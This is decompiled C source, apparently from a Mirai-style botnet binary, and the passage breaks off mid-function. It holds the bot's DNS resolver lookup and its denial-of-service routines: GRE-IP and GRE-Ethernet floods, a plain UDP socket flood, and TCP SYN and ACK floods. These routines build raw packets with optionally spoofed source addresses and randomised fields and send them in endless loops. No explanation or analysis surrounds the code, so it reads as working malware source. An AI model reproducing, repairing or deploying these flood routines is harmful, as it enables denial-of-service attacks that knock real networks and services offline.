// ---- get_dns_resolver @ 00011190 ----

void get_dns_resolver(void)

{
  char *__file;
  int iVar1;
  ssize_t sVar2;
  undefined4 uVar3;
  uint32_t __hostlong;
  int iVar4;
  uint uVar5;
  byte *pbVar6;
  bool bVar7;
  char local_830 [32];
  byte abStack_810 [2048];
  
  table_unlock_val(0x16);
  __file = (char *)table_retrieve_val(0x16,0);
  iVar1 = open(__file,0);
  table_lock_val(0x16);
  if (-1 < iVar1) {
    sVar2 = read(iVar1,abStack_810,0x800);
    close(iVar1);
    table_unlock_val(0x17);
    uVar3 = table_retrieve_val(0x17,0);
    iVar1 = util_stristr(abStack_810,sVar2,uVar3);
    table_lock_val(0x17);
    if ((iVar1 != -1) && (iVar1 < sVar2)) {
      uVar5 = (uint)abStack_810[iVar1];
      iVar4 = iVar1;
      if (uVar5 == 0x20 || uVar5 == 9) {
        iVar4 = iVar1 + 1;
        if (iVar4 < sVar2) {
          pbVar6 = abStack_810 + iVar1;
          do {
            pbVar6 = pbVar6 + 1;
            uVar5 = (uint)*pbVar6;
            if (uVar5 != 9 && uVar5 != 0x20) goto LAB_00011244;
            iVar4 = iVar4 + 1;
          } while (sVar2 != iVar4);
        }
      }
      else {
LAB_00011244:
        pbVar6 = abStack_810 + iVar4;
        while( true ) {
          bVar7 = 0x2d < uVar5;
          if (uVar5 != 0x2e) {
            bVar7 = 8 < uVar5 - 0x30;
          }
          if ((bVar7 && (uVar5 != 0x2e && uVar5 - 0x30 != 9)) || (iVar4 == sVar2 + -1)) {
            util_memcpy(local_830,abStack_810 + iVar1,iVar4 - iVar1);
            local_830[iVar4 - iVar1] = '\0';
            inet_addr(local_830);
            return;
          }
          iVar4 = iVar4 + 1;
          if (sVar2 <= iVar4) break;
          pbVar6 = pbVar6 + 1;
          uVar5 = (uint)*pbVar6;
        }
      }
    }
  }
  uVar5 = rand_next();
  uVar5 = uVar5 & 3;
  if (uVar5 == 2) {
    htonl(0x40064006);
    return;
  }
  if (uVar5 == 3) {
    htonl(0x4020202);
    return;
  }
  if (uVar5 == 1) {
    __hostlong = 0x4a522a2a;
  }
  else {
    __hostlong = 0x8080808;
  }
  htonl(__hostlong);
  return;
}

// ---- attack_method_greip @ 0001133c ----

void attack_method_greip(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  undefined1 uVar1;
  undefined1 uVar2;
  char cVar3;
  char cVar4;
  char cVar5;
  ushort __hostshort;
  uint16_t __hostshort_00;
  uint16_t __hostshort_01;
  uint16_t uVar6;
  undefined2 uVar7;
  short sVar8;
  void *pvVar9;
  int iVar10;
  int iVar11;
  int __fd;
  int iVar12;
  undefined1 *puVar13;
  undefined4 uVar14;
  sockaddr *__addr;
  uint32_t uVar15;
  uint uVar16;
  void *__buf;
  short local_38;
  int local_2c [2];
  
  pvVar9 = calloc(param_1,4);
  uVar1 = attack_get_opt_int(param_3,param_4,2,0);
  __hostshort = attack_get_opt_int(param_3,param_4,3,0xffff);
  uVar2 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar3 = attack_get_opt_int(param_3,param_4,5,1);
  __hostshort_00 = attack_get_opt_int(param_3,param_4,6,0xffff);
  __hostshort_01 = attack_get_opt_int(param_3,param_4,7,0xffff);
  iVar10 = attack_get_opt_int(param_3,param_4,0,0x200);
  cVar4 = attack_get_opt_int(param_3,param_4,1);
  cVar5 = attack_get_opt_int(param_3,param_4,0x13,0);
  iVar11 = attack_get_opt_int(param_3,param_4,0x19,
                              **(undefined4 **)(DAT_00011870 + 0x11454 + DAT_00011874));
  __fd = socket(2,3,6);
  if (__fd != -1) {
    local_2c[0] = 1;
    iVar12 = setsockopt(__fd,0,3,local_2c,4);
    if (iVar12 != -1) {
      local_2c[0] = 0;
      if (param_1 != 0) {
        local_38 = (short)iVar10;
        do {
          iVar12 = local_2c[0];
          puVar13 = (undefined1 *)calloc(0x5e6,4);
          *puVar13 = 0x45;
          puVar13[1] = uVar1;
          *(undefined1 **)((int)pvVar9 + iVar12 * 4) = puVar13;
          uVar6 = htons(local_38 + 0x34);
          *(uint16_t *)(puVar13 + 2) = uVar6;
          uVar6 = htons(__hostshort);
          *(uint16_t *)(puVar13 + 4) = uVar6;
          puVar13[8] = uVar2;
          if (cVar3 != '\0') {
            uVar6 = htons(0x4000);
            *(uint16_t *)(puVar13 + 6) = uVar6;
          }
          *(int *)(puVar13 + 0xc) = iVar11;
          puVar13[9] = 0x2f;
          *(undefined4 *)(puVar13 + 0x10) = *(undefined4 *)(local_2c[0] * 0x18 + param_2 + 0x10);
          uVar6 = htons(0x800);
          puVar13[0x18] = 0x45;
          *(uint16_t *)(puVar13 + 0x16) = uVar6;
          puVar13[0x19] = uVar1;
          uVar6 = htons(local_38 + 0x1c);
          *(uint16_t *)(puVar13 + 0x1a) = uVar6;
          uVar6 = htons(~__hostshort);
          *(uint16_t *)(puVar13 + 0x1c) = uVar6;
          puVar13[0x20] = uVar2;
          if (cVar3 != '\0') {
            uVar6 = htons(0x4000);
            *(uint16_t *)(puVar13 + 0x1e) = uVar6;
          }
          puVar13[0x21] = 0x11;
          iVar12 = rand_next();
          *(int *)(puVar13 + 0x24) = iVar12;
          iVar12 = 0x3ff - iVar12;
          if (cVar5 != '\0') {
            iVar12 = *(int *)(puVar13 + 0x10);
          }
          *(int *)(puVar13 + 0x28) = iVar12;
          uVar6 = htons(__hostshort_00);
          *(uint16_t *)(puVar13 + 0x2c) = uVar6;
          uVar6 = htons(__hostshort_01);
          *(uint16_t *)(puVar13 + 0x2e) = uVar6;
          uVar6 = htons(local_38 + 8);
          local_2c[0] = local_2c[0] + 1;
          *(uint16_t *)(puVar13 + 0x30) = uVar6;
        } while (local_2c[0] < (int)param_1);
      }
      do {
        do {
          local_2c[0] = 0;
        } while (param_1 == 0);
        do {
          iVar12 = local_2c[0] * 0x18 + param_2;
          __buf = *(void **)((int)pvVar9 + local_2c[0] * 4);
          if (*(byte *)(iVar12 + 0x14) < 0x20) {
            uVar15 = ntohl(*(uint32_t *)(iVar12 + 0x10));
            uVar16 = rand_next();
            uVar15 = htonl(uVar15 + (uVar16 >> *(sbyte *)(local_2c[0] * 0x18 + param_2 + 0x14)));
            *(uint32_t *)((int)__buf + 0x10) = uVar15;
            if (iVar11 != -1) goto LAB_000116c4;
LAB_000117d8:
            uVar14 = rand_next();
            *(undefined4 *)((int)__buf + 0xc) = uVar14;
            if (__hostshort != 0xffff) goto LAB_000116d0;
LAB_000117ec:
            sVar8 = rand_next();
            *(short *)((int)__buf + 4) = sVar8;
            *(short *)((int)__buf + 0x1c) = 999 - sVar8;
            if (__hostshort_00 != 0xffff) goto LAB_000116dc;
LAB_00011810:
            uVar7 = rand_next();
            *(undefined2 *)((int)__buf + 0x2c) = uVar7;
            if (__hostshort_01 != 0xffff) goto LAB_000116e8;
LAB_00011824:
            uVar7 = rand_next();
            *(undefined2 *)((int)__buf + 0x2e) = uVar7;
            if (cVar5 != '\0') {
              uVar14 = *(undefined4 *)((int)__buf + 0x10);
              goto LAB_000116f8;
            }
LAB_0001183c:
            uVar14 = rand_next();
            *(undefined4 *)((int)__buf + 0x28) = uVar14;
          }
          else {
            if (iVar11 == -1) goto LAB_000117d8;
LAB_000116c4:
            if (__hostshort == 0xffff) goto LAB_000117ec;
LAB_000116d0:
            if (__hostshort_00 == 0xffff) goto LAB_00011810;
LAB_000116dc:
            if (__hostshort_01 == 0xffff) goto LAB_00011824;
LAB_000116e8:
            if (cVar5 == '\0') goto LAB_0001183c;
            uVar14 = *(undefined4 *)((int)__buf + 0x10);
LAB_000116f8:
            *(undefined4 *)((int)__buf + 0x28) = uVar14;
          }
          if (cVar4 != '\0') {
            rand_str((int)__buf + 0x34,iVar10);
          }
          *(undefined2 *)((int)__buf + 10) = 0;
          uVar7 = checksum_generic(__buf,0x14);
          *(undefined2 *)((int)__buf + 10) = uVar7;
          *(undefined2 *)((int)__buf + 0x22) = 0;
          uVar7 = checksum_generic((int)__buf + 0x18,0x14);
          *(undefined2 *)((int)__buf + 0x22) = uVar7;
          *(undefined2 *)((int)__buf + 0x32) = 0;
          uVar7 = checksum_tcpudp((int)__buf + 0x18,(int)__buf + 0x2c,
                                  *(undefined2 *)((int)__buf + 0x30),iVar10 + 8);
          *(undefined2 *)((int)__buf + 0x32) = uVar7;
          __addr = (sockaddr *)(param_2 + local_2c[0] * 0x18);
          *(undefined4 *)(__addr->sa_data + 2) = *(undefined4 *)((int)__buf + 0x10);
          *(undefined4 *)(param_2 + local_2c[0] * 0x18) = 2;
          sendto(__fd,__buf,iVar10 + 0x34,0x4000,__addr,0x10);
          local_2c[0] = local_2c[0] + 1;
        } while (local_2c[0] < (int)param_1);
      } while( true );
    }
    close(__fd);
  }
  return;
}

// ---- attack_method_greeth @ 00011878 ----

void attack_method_greeth(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  undefined1 uVar1;
  undefined1 uVar2;
  char cVar3;
  char cVar4;
  char cVar5;
  ushort __hostshort;
  uint16_t __hostshort_00;
  uint16_t __hostshort_01;
  uint16_t uVar6;
  undefined2 uVar7;
  short sVar8;
  void *pvVar9;
  int iVar10;
  int iVar11;
  int __fd;
  int iVar12;
  undefined1 *puVar13;
  undefined4 uVar14;
  sockaddr *__addr;
  uint32_t uVar15;
  uint uVar16;
  void *__buf;
  short local_3c;
  int local_38;
  undefined4 local_34;
  undefined4 local_30;
  undefined4 local_2c;
  
  pvVar9 = calloc(param_1,4);
  uVar1 = attack_get_opt_int(param_3,param_4,2,0);
  __hostshort = attack_get_opt_int(param_3,param_4,3,0xffff);
  uVar2 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar3 = attack_get_opt_int(param_3,param_4,5,1);
  __hostshort_00 = attack_get_opt_int(param_3,param_4,6,0xffff);
  __hostshort_01 = attack_get_opt_int(param_3,param_4,7,0xffff);
  iVar10 = attack_get_opt_int(param_3,param_4,0,0x200);
  cVar4 = attack_get_opt_int(param_3,param_4,1);
  cVar5 = attack_get_opt_int(param_3,param_4,0x13,0);
  iVar11 = attack_get_opt_int(param_3,param_4,0x19,
                              **(undefined4 **)(DAT_00011e24 + 0x11990 + DAT_00011e28));
  __fd = socket(2,3,6);
  if (__fd != -1) {
    local_38 = 1;
    iVar12 = setsockopt(__fd,0,3,&local_38,4);
    if (iVar12 != -1) {
      local_38 = 0;
      if (param_1 != 0) {
        local_3c = (short)iVar10;
        do {
          iVar12 = local_38;
          puVar13 = (undefined1 *)calloc(0x5e6,4);
          *puVar13 = 0x45;
          puVar13[1] = uVar1;
          *(undefined1 **)((int)pvVar9 + iVar12 * 4) = puVar13;
          uVar6 = htons(local_3c + 0x42);
          *(uint16_t *)(puVar13 + 2) = uVar6;
          uVar6 = htons(__hostshort);
          *(uint16_t *)(puVar13 + 4) = uVar6;
          puVar13[8] = uVar2;
          if (cVar3 != '\0') {
            uVar6 = htons(0x4000);
            *(uint16_t *)(puVar13 + 6) = uVar6;
          }
          *(int *)(puVar13 + 0xc) = iVar11;
          puVar13[9] = 0x2f;
          *(undefined4 *)(puVar13 + 0x10) = *(undefined4 *)(local_38 * 0x18 + param_2 + 0x10);
          uVar6 = htons(0x6558);
          *(uint16_t *)(puVar13 + 0x16) = uVar6;
          uVar6 = htons(0x800);
          puVar13[0x26] = 0x45;
          *(uint16_t *)(puVar13 + 0x24) = uVar6;
          puVar13[0x27] = uVar1;
          uVar6 = htons(local_3c + 0x1c);
          *(uint16_t *)(puVar13 + 0x28) = uVar6;
          uVar6 = htons(~__hostshort);
          *(uint16_t *)(puVar13 + 0x2a) = uVar6;
          puVar13[0x2e] = uVar2;
          if (cVar3 != '\0') {
            uVar6 = htons(0x4000);
            *(uint16_t *)(puVar13 + 0x2c) = uVar6;
          }
          puVar13[0x2f] = 0x11;
          iVar12 = rand_next();
          *(int *)(puVar13 + 0x32) = iVar12;
          iVar12 = 0x3ff - iVar12;
          if (cVar5 != '\0') {
            iVar12 = *(int *)(puVar13 + 0x10);
          }
          *(int *)(puVar13 + 0x36) = iVar12;
          uVar6 = htons(__hostshort_00);
          *(uint16_t *)(puVar13 + 0x3a) = uVar6;
          uVar6 = htons(__hostshort_01);
          *(uint16_t *)(puVar13 + 0x3c) = uVar6;
          uVar6 = htons(local_3c + 8);
          local_38 = local_38 + 1;
          *(uint16_t *)(puVar13 + 0x3e) = uVar6;
        } while (local_38 < (int)param_1);
      }
      do {
        do {
          local_38 = 0;
        } while (param_1 == 0);
        do {
          iVar12 = local_38 * 0x18 + param_2;
          __buf = *(void **)((int)pvVar9 + local_38 * 4);
          if (*(byte *)(iVar12 + 0x14) < 0x20) {
            uVar15 = ntohl(*(uint32_t *)(iVar12 + 0x10));
            uVar16 = rand_next();
            uVar15 = htonl(uVar15 + (uVar16 >> *(sbyte *)(local_38 * 0x18 + param_2 + 0x14)));
            *(uint32_t *)((int)__buf + 0x10) = uVar15;
            if (iVar11 == -1) goto LAB_00011d98;
LAB_00011c2c:
            if (__hostshort != 0xffff) goto LAB_00011c38;
LAB_00011dac:
            sVar8 = rand_next();
            *(short *)((int)__buf + 4) = sVar8;
            *(short *)((int)__buf + 0x2a) = 999 - sVar8;
            if (__hostshort_00 == 0xffff) goto LAB_00011dd0;
LAB_00011c44:
            if (__hostshort_01 != 0xffff) goto LAB_00011c50;
LAB_00011de4:
            uVar7 = rand_next();
            *(undefined2 *)((int)__buf + 0x3c) = uVar7;
            if (cVar5 == '\0') goto LAB_00011dfc;
            uVar14 = *(undefined4 *)((int)__buf + 0x10);
          }
          else {
            if (iVar11 != -1) goto LAB_00011c2c;
LAB_00011d98:
            uVar14 = rand_next();
            *(undefined4 *)((int)__buf + 0xc) = uVar14;
            if (__hostshort == 0xffff) goto LAB_00011dac;
LAB_00011c38:
            if (__hostshort_00 != 0xffff) goto LAB_00011c44;
LAB_00011dd0:
            uVar7 = rand_next();
            *(undefined2 *)((int)__buf + 0x3a) = uVar7;
            if (__hostshort_01 == 0xffff) goto LAB_00011de4;
LAB_00011c50:
            if (cVar5 == '\0') {
LAB_00011dfc:
              uVar14 = rand_next();
            }
            else {
              uVar14 = *(undefined4 *)((int)__buf + 0x10);
            }
          }
          *(undefined4 *)((int)__buf + 0x36) = uVar14;
          local_34 = rand_next();
          local_30 = rand_next();
          local_2c = rand_next();
          util_memcpy((int)__buf + 0x18,&local_34,4);
          util_memcpy((int)__buf + 0x1e,&local_30,4);
          util_memcpy((int)__buf + 0x1c,&local_2c,2);
          util_memcpy((int)__buf + 0x22,(int)&local_2c + 2,2);
          if (cVar4 != '\0') {
            rand_str((int)__buf + 0x42,iVar10);
          }
          *(undefined2 *)((int)__buf + 10) = 0;
          uVar7 = checksum_generic(__buf,0x14);
          *(undefined2 *)((int)__buf + 10) = uVar7;
          *(undefined2 *)((int)__buf + 0x30) = 0;
          uVar7 = checksum_generic((int)__buf + 0x26,0x14);
          *(undefined2 *)((int)__buf + 0x30) = uVar7;
          *(undefined2 *)((int)__buf + 0x40) = 0;
          uVar7 = checksum_tcpudp((int)__buf + 0x26,(int)__buf + 0x3a,
                                  *(undefined2 *)((int)__buf + 0x3e),iVar10 + 8);
          *(undefined2 *)((int)__buf + 0x40) = uVar7;
          __addr = (sockaddr *)(param_2 + local_38 * 0x18);
          *(undefined4 *)(__addr->sa_data + 2) = *(undefined4 *)((int)__buf + 0x10);
          *(undefined4 *)(param_2 + local_38 * 0x18) = 2;
          sendto(__fd,__buf,iVar10 + 0x42,0x4000,__addr,0x10);
          local_38 = local_38 + 1;
        } while (local_38 < (int)param_1);
      } while( true );
    }
    close(__fd);
  }
  return;
}

// ---- attack_method_std @ 00011e2c ----

void attack_method_std(size_t param_1,sockaddr *param_2,undefined4 param_3,undefined4 param_4)

{
  char cVar1;
  uint16_t __hostshort;
  uint16_t uVar2;
  void *pvVar3;
  void *pvVar4;
  uint uVar5;
  void *pvVar6;
  int __fd;
  uint32_t uVar7;
  uint uVar8;
  int *piVar9;
  size_t sVar10;
  undefined4 *puVar11;
  undefined4 *local_50;
  uint16_t local_48;
  sockaddr local_38;
  
  pvVar3 = calloc(param_1,4);
  pvVar4 = calloc(param_1,4);
  __hostshort = attack_get_opt_int(param_3,param_4,7,0xffff);
  uVar2 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar5 = attack_get_opt_int(param_3,param_4,0,0x400);
  cVar1 = attack_get_opt_int(param_3,param_4,1);
  local_38.sa_family = 0;
  local_38.sa_data[0] = '\0';
  local_38.sa_data[1] = '\0';
  local_38.sa_data[2] = '\0';
  local_38.sa_data[3] = '\0';
  local_38.sa_data[4] = '\0';
  local_38.sa_data[5] = '\0';
  local_38.sa_data[6] = '\0';
  local_38.sa_data[7] = '\0';
  local_38.sa_data[8] = '\0';
  local_38.sa_data[9] = '\0';
  local_38.sa_data[10] = '\0';
  local_38.sa_data[0xb] = '\0';
  local_38.sa_data[0xc] = '\0';
  local_38.sa_data[0xd] = '\0';
  if (uVar2 == 0xffff) {
    local_48 = rand_next();
  }
  else {
    local_48 = htons(uVar2);
  }
  if (param_1 != 0) {
    piVar9 = (int *)((int)pvVar4 + -4);
    puVar11 = (undefined4 *)((int)pvVar3 + -4);
    sVar10 = 0;
    do {
      while( true ) {
        pvVar6 = calloc(0xffff,1);
        puVar11 = puVar11 + 1;
        *puVar11 = pvVar6;
        if (__hostshort == 0xffff) {
          uVar2 = rand_next();
        }
        else {
          uVar2 = htons(__hostshort);
        }
        *(uint16_t *)param_2->sa_data = uVar2;
        __fd = socket(2,2,0);
        piVar9 = piVar9 + 1;
        *piVar9 = __fd;
        if (__fd == -1) {
          return;
        }
        local_38.sa_data._0_2_ = local_48;
        local_38.sa_family = 2;
        local_38.sa_data[2] = '\0';
        local_38.sa_data[3] = '\0';
        local_38.sa_data[4] = '\0';
        local_38.sa_data[5] = '\0';
        bind(__fd,&local_38,0x10);
        if ((byte)param_2[1].sa_data[2] < 0x20) break;
        sVar10 = sVar10 + 1;
        connect(__fd,param_2,0x10);
        param_2 = (sockaddr *)(param_2[1].sa_data + 6);
        if (sVar10 == param_1) goto LAB_00011fb4;
      }
      uVar7._0_2_ = param_2[1].sa_family;
      uVar7._2_1_ = param_2[1].sa_data[0];
      uVar7._3_1_ = param_2[1].sa_data[1];
      sVar10 = sVar10 + 1;
      uVar7 = ntohl(uVar7);
      uVar8 = rand_next();
      uVar7 = htonl(uVar7 + (uVar8 >> param_2[1].sa_data[2]));
      *(uint32_t *)(param_2->sa_data + 2) = uVar7;
      connect(__fd,param_2,0x10);
      param_2 = (sockaddr *)(param_2[1].sa_data + 6);
    } while (sVar10 != param_1);
  }
LAB_00011fb4:
  local_50 = (undefined4 *)((int)pvVar3 + -4);
  uVar5 = uVar5 & 0xffff;
  while (param_1 != 0) {
    while (cVar1 == '\0') {
      sVar10 = 0;
      piVar9 = (int *)((int)pvVar4 + -4);
      puVar11 = local_50;
      do {
        puVar11 = puVar11 + 1;
        piVar9 = piVar9 + 1;
        sVar10 = sVar10 + 1;
        send(*piVar9,(void *)*puVar11,uVar5,0x4000);
      } while (sVar10 != param_1);
      if (param_1 == 0) goto LAB_00012000;
    }
    sVar10 = 0;
    piVar9 = (int *)((int)pvVar4 + -4);
    puVar11 = local_50;
    do {
      puVar11 = puVar11 + 1;
      pvVar3 = (void *)*puVar11;
      sVar10 = sVar10 + 1;
      rand_str(pvVar3,uVar5);
      piVar9 = piVar9 + 1;
      send(*piVar9,pvVar3,uVar5,0x4000);
    } while (sVar10 != param_1);
  }
LAB_00012000:
  do {
  } while( true );
}

// ---- attack_method_tcpsyn @ 000120c0 ----
void attack_method_tcpsyn(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  undefined1 uVar1;
  undefined1 uVar2;
  char cVar3;
  uint16_t __hostshort;
  uint16_t __hostshort_00;
  uint16_t __hostshort_01;
  ushort uVar4;
  ushort uVar5;
  ushort uVar6;
  ushort uVar7;
  ushort uVar8;
  ushort uVar9;
  ushort uVar10;
  uint16_t uVar11;
  undefined2 uVar12;
  void *pvVar13;
  int iVar14;
  int iVar15;
  int iVar16;
  int __fd;
  int iVar17;
  undefined4 uVar18;
  undefined1 *puVar19;
  uint32_t uVar20;
  uint uVar21;
  sockaddr *__addr;
  void *__buf;
  uint16_t local_68;
  int local_2c [2];
  
  pvVar13 = calloc(param_1,4);
  uVar1 = attack_get_opt_int(param_3,param_4,2,0);
  __hostshort = attack_get_opt_int(param_3,param_4,3,0xffff);
  uVar2 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar3 = attack_get_opt_int(param_3,param_4,5,1);
  __hostshort_00 = attack_get_opt_int(param_3,param_4,6,0xffff);
  __hostshort_01 = attack_get_opt_int(param_3,param_4,7,0xffff);
  iVar14 = attack_get_opt_int(param_3,param_4,0x11,0xffff);
  iVar15 = attack_get_opt_int(param_3,param_4,0x12,0);
  uVar4 = attack_get_opt_int(param_3,param_4,0xb,0);
  uVar5 = attack_get_opt_int(param_3,param_4,0xc,0);
  uVar6 = attack_get_opt_int(param_3,param_4,0xd,0);
  uVar7 = attack_get_opt_int(param_3,param_4,0xe,0);
  uVar8 = attack_get_opt_int(param_3,param_4,0xf,1);
  uVar9 = attack_get_opt_int(param_3,param_4,0x10,0);
  iVar16 = attack_get_opt_ip(param_3,param_4,0x19,
                             **(undefined4 **)(DAT_00012674 + 0x12250 + DAT_00012678));
  __fd = socket(2,3,6);
  if (__fd != -1) {
    local_2c[0] = 1;
    iVar17 = setsockopt(__fd,0,3,local_2c,4);
    if (iVar17 != -1) {
      local_2c[0] = 0;
      if (param_1 != 0) {
        local_68 = (uint16_t)iVar14;
        do {
          iVar17 = local_2c[0];
          puVar19 = (undefined1 *)calloc(0x80,1);
          *(undefined1 **)((int)pvVar13 + iVar17 * 4) = puVar19;
          puVar19[1] = uVar1;
          *puVar19 = 0x45;
          uVar11 = htons(0x3c);
          *(uint16_t *)(puVar19 + 2) = uVar11;
          uVar11 = htons(__hostshort);
          *(uint16_t *)(puVar19 + 4) = uVar11;
          puVar19[8] = uVar2;
          if (cVar3 != '\0') {
            uVar11 = htons(0x4000);
            *(uint16_t *)(puVar19 + 6) = uVar11;
          }
          *(int *)(puVar19 + 0xc) = iVar16;
          *(undefined4 *)(puVar19 + 0x10) = *(undefined4 *)(local_2c[0] * 0x18 + param_2 + 0x10);
          puVar19[9] = 6;
          uVar11 = htons(__hostshort_00);
          *(uint16_t *)(puVar19 + 0x14) = uVar11;
          uVar11 = htons(__hostshort_01);
          *(uint16_t *)(puVar19 + 0x16) = uVar11;
          uVar11 = htons(local_68);
          *(uint *)(puVar19 + 0x18) = (uint)uVar11;
          *(ushort *)(puVar19 + 0x20) =
               (uVar9 & 1) << 8 | 0xa0 | (uVar8 & 1) << 9 | (uVar7 & 1) << 10 | (uVar6 & 1) << 0xb |
               (uVar5 & 1) << 0xc | (uVar4 & 1) << 0xd | *(ushort *)(puVar19 + 0x20) & 0xc00f;
          *(undefined2 *)(puVar19 + 0x28) = 0x402;
          uVar10 = rand_next();
          uVar11 = htons((uVar10 & 0xf) + 0x578);
          *(undefined4 *)(puVar19 + 0x2c) = 0xa080204;
          *(uint16_t *)(puVar19 + 0x2a) = uVar11;
          uVar18 = rand_next();
          local_2c[0] = local_2c[0] + 1;
          *(undefined4 *)(puVar19 + 0x30) = uVar18;
          *(undefined4 *)(puVar19 + 0x38) = 0x6030301;
          *(undefined4 *)(puVar19 + 0x34) = 0;
        } while (local_2c[0] < (int)param_1);
      }
      do {
        do {
          local_2c[0] = 0;
        } while (param_1 == 0);
        do {
          iVar17 = local_2c[0] * 0x18 + param_2;
          __buf = *(void **)((int)pvVar13 + local_2c[0] * 4);
          if (*(byte *)(iVar17 + 0x14) < 0x20) {
            uVar20 = ntohl(*(uint32_t *)(iVar17 + 0x10));
            uVar21 = rand_next();
            uVar20 = htonl(uVar20 + (uVar21 >> *(sbyte *)(local_2c[0] * 0x18 + param_2 + 0x14)));
            *(uint32_t *)((int)__buf + 0x10) = uVar20;
          }
          if (iVar16 == -1) {
            uVar18 = rand_next();
            *(undefined4 *)((int)__buf + 0xc) = uVar18;
          }
          if (__hostshort == 0xffff) {
            uVar12 = rand_next();
            *(undefined2 *)((int)__buf + 4) = uVar12;
          }
          if (__hostshort_00 == 0xffff) {
            uVar12 = rand_next();
            *(undefined2 *)((int)__buf + 0x14) = uVar12;
          }
          if (__hostshort_01 == 0xffff) {
            uVar12 = rand_next();
            *(undefined2 *)((int)__buf + 0x16) = uVar12;
          }
          if (iVar14 == 0xffff) {
            uVar18 = rand_next();
            *(undefined4 *)((int)__buf + 0x18) = uVar18;
          }
          if (iVar15 == 0xffff) {
            uVar18 = rand_next();
            *(undefined4 *)((int)__buf + 0x1c) = uVar18;
          }
          if ((uVar4 & 0xff) != 0) {
            uVar12 = rand_next();
            *(undefined2 *)((int)__buf + 0x26) = uVar12;
          }
          *(undefined2 *)((int)__buf + 10) = 0;
          uVar12 = checksum_generic(__buf,0x14);
          *(undefined2 *)((int)__buf + 0x24) = 0;
          *(undefined2 *)((int)__buf + 10) = uVar12;
          uVar11 = htons(0x28);
          uVar12 = checksum_tcpudp(__buf,(int)__buf + 0x14,uVar11,0x28);
          *(undefined2 *)((int)__buf + 0x24) = uVar12;
          __addr = (sockaddr *)(local_2c[0] * 0x18 + param_2);
          *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)__buf + 0x16);
          sendto(__fd,__buf,0x3c,0x4000,__addr,0x10);
          local_2c[0] = local_2c[0] + 1;
        } while (local_2c[0] < (int)param_1);
      } while( true );
    }
    close(__fd);
  }
  return;
}

// ---- attack_method_tcpack @ 0001267c ----
void attack_method_tcpack(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  undefined1 uVar1;
  undefined1 uVar2;
  char cVar3;
  char cVar4;
  uint16_t __hostshort;
  uint16_t __hostshort_00;
  uint16_t __hostshort_01;
  ushort uVar5;
  ushort uVar6;
  ushort uVar7;
  ushort uVar8;
  ushort uVar9;
  ushort uVar10;
  undefined2 uVar11;
  uint16_t uVar12;
  void *pvVar13;
  int iVar14;
  int iVar15;
  int iVar16;
  int iVar17;
  int __fd;
  int iVar18;
  undefined1 *puVar19;
  uint32_t uVar20;
  uint uVar21;
  undefined4 uVar22;
  sockaddr *__addr;
  void *__buf;
  uint16_t local_68;
  int local_2c [2];
  
  pvVar13 = calloc(param_1,4);
  uVar1 = attack_get_opt_int(param_3,param_4,2,0);
  __hostshort = attack_get_opt_int(param_3,param_4,3,0xffff);
  uVar2 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar3 = attack_get_opt_int(param_3,param_4,5,0);
  __hostshort_00 = attack_get_opt_int(param_3,param_4,6,0xffff);
  __hostshort_01 = attack_get_opt_int(param_3,param_4,7,0xffff);
  iVar14 = attack_get_opt_int(param_3,param_4,0x11,0xffff);
  iVar15 = attack_get_opt_int(param_3,param_4,0x12,0xffff);
  uVar5 = attack_get_opt_int(param_3,param_4,0xb,0);
  uVar6 = attack_get_opt_int(param_3,param_4,0xc,1);
  uVar7 = attack_get_opt_int(param_3,param_4,0xd,0);
  uVar8 = attack_get_opt_int(param_3,param_4,0xe,0);
  uVar9 = attack_get_opt_int(param_3,param_4,0xf,0);
  uVar10 = attack_get_opt_int(param_3,param_4,0x10,0);
  iVar16 = attack_get_opt_int(param_3,param_4,0,0x200);
  cVar4 = attack_get_opt_int(param_3,param_4,1);
  iVar17 = attack_get_opt_ip(param_3,param_4,0x19,
                             **(undefined4 **)(DAT_00012c5c + 0x1283c + DAT_00012c60));
  __fd = socket(2,3,6);
  if (__fd != -1) {
    local_2c[0] = 1;
    iVar18 = setsockopt(__fd,0,3,local_2c,4);
    if (iVar18 != -1) {
      local_2c[0] = 0;
      if (param_1 != 0) {
        local_68 = (uint16_t)iVar14;
        do {
          iVar18 = local_2c[0];
          puVar19 = (undefined1 *)calloc(0x5e6,1);
          *(undefined1 **)((int)pvVar13 + iVar18 * 4) = puVar19;
          *puVar19 = 0x45;
          puVar19[1] = uVar1;
          uVar12 = htons((short)iVar16 + 0x28);
          *(uint16_t *)(puVar19 + 2) = uVar12;
          uVar12 = htons(__hostshort);
          *(uint16_t *)(puVar19 + 4) = uVar12;
          puVar19[8] = uVar2;
          if (cVar3 != '\0') {
            uVar12 = htons(0x4000);
            *(uint16_t *)(puVar19 + 6) = uVar12;
          }
          *(int *)(puVar19 + 0xc) = iVar17;
          *(undefined4 *)(puVar19 + 0x10) = *(undefined4 *)(local_2c[0] * 0x18 + param_2 + 0x10);
          puVar19[9] = 6;
          uVar12 = htons(__hostshort_00);
          *(uint16_t *)(puVar19 + 0x14) = uVar12;
          uVar12 = htons(__hostshort_01);
          *(uint16_t *)(puVar19 + 0x16) = uVar12;
          uVar12 = htons(local_68);
          *(uint *)(puVar19 + 0x18) = (uint)uVar12;
          *(ushort *)(puVar19 + 0x20) =
               (uVar10 & 1) << 8 | 0x50 | (uVar9 & 1) << 9 | (uVar8 & 1) << 10 | (uVar7 & 1) << 0xb
               | (uVar6 & 1) << 0xc | (uVar5 & 1) << 0xd | *(ushort *)(puVar19 + 0x20) & 0xc00f;
          uVar11 = rand_next();
          *(undefined2 *)(puVar19 + 0x22) = uVar11;
          if ((uVar7 & 0xff) != 0) {
            puVar19[0x21] = puVar19[0x21] | 8;
          }
          rand_str(puVar19 + 0x28,iVar16);
          local_2c[0] = local_2c[0] + 1;
        } while (local_2c[0] < (int)param_1);
      }
      do {
        do {
          local_2c[0] = 0;
        } while (param_1 == 0);
        do {
          iVar18 = local_2c[0] * 0x18 + param_2;
          __buf = *(void **)((int)pvVar13 + local_2c[0] * 4);
          if (*(byte *)(iVar18 + 0x14) < 0x20) {
